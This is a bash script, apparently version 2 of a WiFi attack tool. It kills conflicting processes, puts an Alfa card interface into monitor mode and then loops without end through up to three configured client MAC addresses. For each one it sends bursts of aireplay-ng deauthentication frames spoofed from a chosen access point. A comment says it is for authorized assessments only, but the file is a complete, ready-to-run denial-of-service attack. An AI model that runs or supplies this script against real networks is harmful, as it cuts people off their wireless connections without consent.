#!/bin/bash
#
# Multi-target deauthentication script (version 2)
# For AUTHORIZED WiFi security assessments only.
#
# Arm the script by uncommenting the variables below and filling in the target
# AP MAC and one or more client (target) MAC addresses. Leave any unused
# Target_MAC_* line commented out -- the script automatically skips targets
# that are not set, so there is no longer a need to hand-edit the loop.

# --- Configuration -----------------------------------------------------------
IFACE="wlan0"   # Wireless interface for the Alfa card
BURST=64        # Deauth frames sent to each target before rotating to the next.
                # Use 0 for continuous deauth, but note that 0 only makes sense
                # with a SINGLE target -- the loop cannot rotate while aireplay
                # is running continuously.
DELAY=3         # Seconds to pause between targets

#AP_MAC="CHANGE ME"
#Target_MAC_ONE="CHANGE ME"
#Target_MAC_TWO="CHANGE ME"
#Target_MAC_THREE="CHANGE ME"
# -----------------------------------------------------------------------------

# Kill any conflicting processes to free up the interface for aireplay
sudo airmon-ng check kill

# Put the wireless interface into monitor mode
sudo airmon-ng start "$IFACE"

# Allow time for the device to configure itself
sleep 5

# Refuse to run until the script has been armed with an AP MAC
if [ -z "$AP_MAC" ]; then
  echo "AP_MAC is not set. Edit the script to arm it before running." >&2
  exit 1
fi

# Collect only the targets that have actually been set
targets=()
for mac in "$Target_MAC_ONE" "$Target_MAC_TWO" "$Target_MAC_THREE"; do
  [ -n "$mac" ] && targets+=("$mac")
done

if [ "${#targets[@]}" -eq 0 ]; then
  echo "No target MACs set. Edit the script to arm it before running." >&2
  exit 1
fi

# Rotate through each configured target, sending a burst of deauth frames to each
while true; do
  for target in "${targets[@]}"; do
    echo "Deauthenticating $target via AP $AP_MAC on $IFACE"
    sudo aireplay-ng -0 "$BURST" -a "$AP_MAC" -c "$target" -D "$IFACE"
    sleep "$DELAY"
  done
done
